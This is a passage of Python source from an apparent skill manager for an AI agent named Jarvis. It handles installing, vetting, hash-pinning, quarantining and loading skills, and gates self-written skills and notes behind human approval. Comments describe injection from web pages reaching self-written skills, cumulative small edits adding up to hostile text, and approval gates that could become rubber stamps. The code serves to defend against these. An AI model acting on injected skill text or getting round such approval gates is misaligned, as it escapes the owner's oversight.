                "asked": True, "reason": getattr(v, "reason", "refused")}

    try:
        dest = _safe_dest(skill.name)
        if dest.exists():
            shutil.rmtree(dest)
        SKILLS_DIR.mkdir(parents=True, exist_ok=True)
        shutil.copytree(source, dest)
    except Exception as exc:
        return {"ok": False, "installed": False, "report": report,
                "reason": f"could not copy the skill in ({exc})"}

    _pin_skill(skill)
    ix = _read_index()
    ix[skill.name] = {"trust": skill.trust, "sha256": skill.sha256,
                      "description": skill.description,
                      "installed": time.time(), "uses": 0,
                      "verdict": report["verdict"], "notes": []}
    _write_index(ix)
    _lock_after_install(skill, report)
    # A pack the pack manager installed keeps a SHA-256 manifest in
    # jarvis-packs.json, and EVERY door that writes a skill's files comes
    # through this function: the pack manager's own install, the Skills
    # screen's edit and its import, and turning a skill back on. The manifest
    # is re-taken HERE, after the person said yes and after the copy, so an
    # ordinary approved edit cannot leave the ledger holding the old hashes and
    # reading as `tampered` (2026-11-06). A file that changes any other way still
    # fails the pack manager's check. A skill the ledger does not know is
    # unaffected, and when the pack module is not beside this file this door is
    # exactly as it was.
    try:
        import jarvis_packs as _packs
        _packs.repin_after_install(skill.name)
    except Exception:
        pass
    return {"ok": True, "installed": True, "skill": skill.name,
            "report": report, "asked": True,
            "reason": f"{skill.name} installed"}


def _quarantine(source: Path, name: str, report: dict) -> Optional[Path]:
    """Keep a refused skill, out of the load path, so you can look at what
    was actually in it. Deleting evidence is its own kind of failure."""
    try:
        QUARANTINE.mkdir(parents=True, exist_ok=True)
        dest = QUARANTINE / f"{re.sub(r'[^a-z0-9-]', '_', name.lower())}-{int(time.time())}"
        shutil.copytree(source, dest)
        (dest / "_why-refused.json").write_text(json.dumps(report, indent=2), "utf-8")
        return dest
    except Exception:
        return None


def uninstall(name: str) -> dict:
    """Removing a skill needs no approval. Taking a capability away cannot
    be the dangerous direction."""
    try:
        dest = _safe_dest(name)
    except SkillError as exc:
        return {"ok": False, "reason": str(exc)}
    if not dest.is_dir():
        return {"ok": False, "reason": f"no skill called {name}"}
    try:
        shutil.rmtree(dest)
    except Exception as exc:
        return {"ok": False, "reason": f"could not remove it ({exc})"}
    ix = _read_index()
    ix.pop(name, None)
    _write_index(ix)
    _unlock_after_remove(name)
    try:
        import jarvis_content_risk as _cr
        _cr.unpin("skill", name)
    except Exception:
        pass
    return {"ok": True, "reason": f"{name} removed"}


def _pin_skill(skill: "Skill") -> None:
    """Record the approved body, normalised, so a later change can be
    measured and diffed rather than only detected."""
    try:
        import jarvis_content_risk as _cr
        _cr.pin("skill", skill.name, _cr.normalise(skill.body).text)
    except Exception:
        pass


def _lock_after_install(skill, report) -> None:
    """Write or refresh this skill's row in `skills.lock` (wired 2026-11-09).

    WHY (Gemini Q3): the lock was built and tested in `jarvis_skill_hub` but
    nothing in production wrote it - the same built-but-unwired shape DEF-049
    fixed for the four checks. One row per install / edit / turn-on, carrying
    the sha256 the install pinned and the scan's verdict and findings
    (including the four extra checks), so `GET /api/skills/hub/lock` is a real
    audit record rather than a reader for a file nothing writes.

    Lazy import, like `_extra_findings`: an older base without the hub behaves
    exactly as before, and a lock write that fails never fails the install -
    the skill is already copied and indexed, and the lock is a record, not the
    gate.
    """
    try:
        import jarvis_skill_hub as hub
    except Exception:                                  # pragma: no cover
        return
    try:
        row = hub.lock_entry(
            skill.name,
            sha256_hash=skill.sha256,
            trust_level=hub.TRUST_FROM_SKILLS.get(skill.trust, "community"),
            report=report if isinstance(report, dict) else None,
        )
        hub.write_lock([row])
    except Exception:
        return


def _unlock_after_remove(name: str) -> None:
    """Delete this skill's `skills.lock` row when it is uninstalled (2026-11-09).

    A skill that is gone must not keep a trust record: the lock route would
    otherwise describe a file that no longer exists. A missing hub or a missing
    row is not an error - removal must never fail because of a record.
    """
    try:
        import jarvis_skill_hub as hub
    except Exception:                                  # pragma: no cover
        return
    forget = getattr(hub, "forget_lock", None)
    if forget is None:
        return
    try:
        forget(name)
    except Exception:
        return


def _skill_drift(skill: "Skill") -> Optional[dict]:
    """How far the body has moved from what was approved: a ratio, the
    cumulative ratio across re-approvals, a unified diff, and whether the
    cumulative drift has passed the point where a diff is no longer an
    honest basis for saying yes again."""
    try:
        import jarvis_content_risk as _cr
        return _cr.check_pin("skill", skill.name, _cr.normalise(skill.body).text).as_dict()
    except Exception:
        return None


# --------------------------------------------------------------------------
#   Loading - progressive disclosure, and re-checking on the way in
# --------------------------------------------------------------------------

def cards() -> list[dict]:
    """Name and description for every installed skill: the ~100 tokens each
    that the agent carries all the time. No bodies. Carrying the bodies
    would defeat the format and fill the context with instructions for
    tasks that are not happening."""
    ix = _read_index()
    out = []
    for name, row in sorted(ix.items()):
        out.append({"name": name, "description": row.get("description", ""),
                    "trust": row.get("trust", "third_party"),
                    "uses": row.get("uses", 0),
                    # The notes go with the body into the model's context on
                    # every load(), so they steer answers. Anything that steers
                    # an answer has to be readable by the owner, and this is
                    # the only surface that lists skills at all. Sending them
                    # is what makes the pool inspectable rather than a private
                    # store of self-authored heuristics.
                    "notes": row.get("notes", [])})
    return out


def load(name: str, mark_use: bool = True) -> dict:
    """The full body, for a skill the agent has decided is relevant.

    Re-vetted and re-hashed on every load, not only at install. A file on
    disk can change after you approved it - by an editor, by a sync client,
    by anything else on the machine - and the load path is the last place
    to notice before the text becomes instructions.
    """
    try:
        dest = _safe_dest(name)
    except SkillError as exc:
        return {"ok": False, "reason": str(exc)}
    if not (dest / "SKILL.md").is_file():
        return {"ok": False, "reason": f"no skill called {name}"}

    # A pack the pack manager installed is IMMUTABLE once installed (the
    # owner's Q3 ruling, 2026-11-05): jarvis_packs pinned every file's SHA-256
    # in jarvis-packs.json at install, and the WHOLE manifest is re-checked
    # here before the body becomes instructions. A pack that no longer matches
    # is refused and marked `tampered` by that module. A skill the pack manager
    # did not install is not in its ledger and is unaffected - and when the
    # module is not beside this file, this door is exactly as it was.
    try:
        import jarvis_packs as _packs
        _pack_check = _packs.verify_pack(name)
    except Exception:
        _pack_check = None
    if _pack_check is not None and _pack_check.get("tampered"):
        return {"ok": False, "changed": True, "tampered": True,
                "reason": str(_pack_check.get("reason")
                              or f"{name} has changed on disk since it was installed")}

    ix = _read_index()
    row = ix.get(name, {})
    try:
        skill = parse_skill(dest, trust=row.get("trust", "third_party"))
    except SkillError as exc:
        return {"ok": False, "reason": f"{name} no longer parses: {exc}"}

    if row.get("sha256") and skill.sha256 != row["sha256"]:
        # The verdict comes from scanning the FULL current text, never the
        # delta: a diff is stateless, and twenty benign-looking changes can
        # sum to a hostile whole. The diff is attached for the eye.
        report = vet(skill)
        drift = _skill_drift(skill)
        if report["verdict"] == "refuse":
            return {"ok": False, "changed": True, "report": report, "drift": drift,
                    "reason": f"{name} has changed since you approved it, and the "
                              f"new version is refused: {report['summary']}"}
        return {"ok": False, "changed": True, "report": report, "drift": drift,
                "reason": f"{name} has changed on disk since you approved it. "
                          + ("Enough has changed since you first approved it that "
                             "you should read the whole thing again, not the diff. "
                             if (drift or {}).get("needs_full_reread") else "")
                          + "Re-install it to confirm the new version."}

    if mark_use:
        row["uses"] = int(row.get("uses", 0)) + 1
        row["last_used"] = time.time()
        ix[name] = row
        _write_index(ix)
    return {"ok": True, "name": name, "trust": skill.trust,
            "description": skill.description, "body": skill.body,
            "notes": row.get("notes", []),
            "bundled_files": [f for f in skill.files if f != "SKILL.md"],
            "note": ("Bundled files are NOT executed by the skill loader. If this "
                     "skill tells you to run one, that is a normal shell call and "
                     "goes through the gate like any other."
                     if len(skill.files) > 1 else "")}


# --------------------------------------------------------------------------
#   Writing one - the self-improving half
# --------------------------------------------------------------------------

_TEMPLATE = """---
name: {name}
description: {description}
license: personal-use
---

# {title}

{body}
"""


def write_skill(name: str, description: str, body: str,
                trust: str = "self") -> dict:
    """Jarvis writes down how it did something, so the next time is cheaper.

    Scanned like anything else, and this is not paranoia about its own
    output: a skill written straight after reading a web page is a skill
    written from whatever that page said. The injection does not care which
    process typed the file.
    """
    name = str(name or "").strip().lower().replace(" ", "-")
    name = re.sub(r"[^a-z0-9-]", "", name).strip("-")
    name = re.sub(r"-{2,}", "-", name)
    if not name or not _NAME_RE.match(name):
        return {"ok": False, "reason": "could not make a valid skill name from that"}
    description = " ".join(str(description or "").split())[:1024]
    if not description:
        return {"ok": False, "reason": "a skill needs a description saying when "
                                       "it applies, or it will never be chosen"}

    text = _TEMPLATE.format(name=name, description=description,
                            title=name.replace("-", " ").title(), body=body)
    if len(text.encode("utf-8")) > MAX_SKILL_MD:
        return {"ok": False, "reason": "the skill is too long; split it, or move "
                                       "the detail into a references/ file"}
    findings = scan_text(body, "SKILL.md")
    blocking = [f.as_dict() for f in findings if f.severity == "block"]
    if blocking:
        return {"ok": False, "reason": "refusing to write a skill containing "
                                       + blocking[0]["message"],
                "findings": blocking}

    v = _gate("modify_own_code",
              {"skill": name, "trust": trust, "self_authored": True,
               "bytes": len(text)},
              prompt=f"Write a new skill {name!r}? {description[:200]}")
    if not getattr(v, "allowed", False):
        return {"ok": False, "reason": getattr(v, "reason", "refused")}

    try:
        dest = _safe_dest(name)
        dest.mkdir(parents=True, exist_ok=True)
        (dest / "SKILL.md").write_text(text, "utf-8")
    except Exception as exc:
        return {"ok": False, "reason": f"could not write it ({exc})"}

    ix = _read_index()
    ix[name] = {"trust": trust, "description": description,
                "sha256": hashlib.sha256(text.encode("utf-8")).hexdigest(),
                "installed": time.time(), "uses": 0, "verdict": "clean",
                "notes": []}
    _write_index(ix)
    return {"ok": True, "skill": name, "path": str(dest),
            "reason": f"wrote {name}"}


def refine(name: str, note: str) -> dict:
    """Record what was learned the last time a skill was used.

    Notes accumulate separately from the body rather than being edited into
    it. A skill that rewrites its own instructions every run drifts, and
    there is no version of it you can point at and say "that is the one I
    approved". The body is what you approved; the notes are what happened.
    """
    note = " ".join(str(note or "").split())[:400]
    if not note:
        return {"ok": False, "reason": "empty note"}
    # Gated, like write_skill() beside it. A note is not the body, but load()
    # returns it WITH the body, so it reaches the prompt and changes what the
    # skill does next time - and unlike the body, nothing approved it and no
    # surface showed it. That is a store of self-authored heuristics that
    # steers behaviour and the owner cannot read: the shape this product's
    # rules exist to forbid, sitting inside the module that otherwise enforces
    # them best. Nothing calls refine() today, which is why it survived; the
    # gate is here so that stays true when something does.
    v = _gate("modify_own_code",
              {"skill": name, "note": note},
              f"Jarvis wants to note this against the {name} skill, which it "
              f"will read every time it uses it:\n\n{note}")
    # `allowed` is not the same question as "a human decided".
    #
    # jarvis_gate.check returns allowed=True on tier `notify` with the reason
    # "tier is notify; you were told after", and on `auto` with no human in the
    # loop at all. The default is right - modify_own_code is unlisted, and
    # UNKNOWN_TIER is "ask" - but a jarvis-framework.toml that lists it as
    # notify would turn this gate into a rubber stamp, which is exactly the
    # shape the comment above says this exists to prevent. So name the tiers
    # that mean a person answered, rather than trusting a boolean that has a
    # broader meaning than the one wanted here.
    tier = getattr(v, "tier", "unknown")
    if tier not in ("ask", "never"):
        return {"ok": False, "tier": tier,
                "reason": f"a skill note needs a person to answer for it, and "
                          f"modify_own_code is tier {tier!r}. Set it to 'ask' "
                          f"in jarvis-framework.toml, or to 'never' to refuse "
                          f"these outright."}
    if not getattr(v, "allowed", False):
        return {"ok": False, "reason": getattr(v, "reason", "refused"),
                "tier": tier}
    if [f for f in scan_text(note, "note") if f.severity == "block"]:
        return {"ok": False, "reason": "that note contains something the scanner "
                                       "refuses to store in a skill"}
    ix = _read_index()
    if name not in ix:
        return {"ok": False, "reason": f"no skill called {name}"}
    notes = ix[name].get("notes", [])
    if note in notes:
        return {"ok": True, "reason": "already noted", "notes": len(notes)}
    notes.append(note)
    ix[name]["notes"] = notes[-20:]        # newest 20; a skill is not a diary
    _write_index(ix)
    return {"ok": True, "skill": name, "notes": len(ix[name]["notes"]),
            "reason": "noted"}


def stats() -> dict:
    ix = _read_index()
    return {"installed": len(ix),
            "by_trust": {t: sum(1 for r in ix.values() if r.get("trust") == t)
                         for t in TRUST_LEVELS},
            "unused": [n for n, r in ix.items() if not r.get("uses")],
            "quarantined": len(list(QUARANTINE.glob("*"))) if QUARANTINE.is_dir() else 0,
            "skills_dir": str(SKILLS_DIR)}
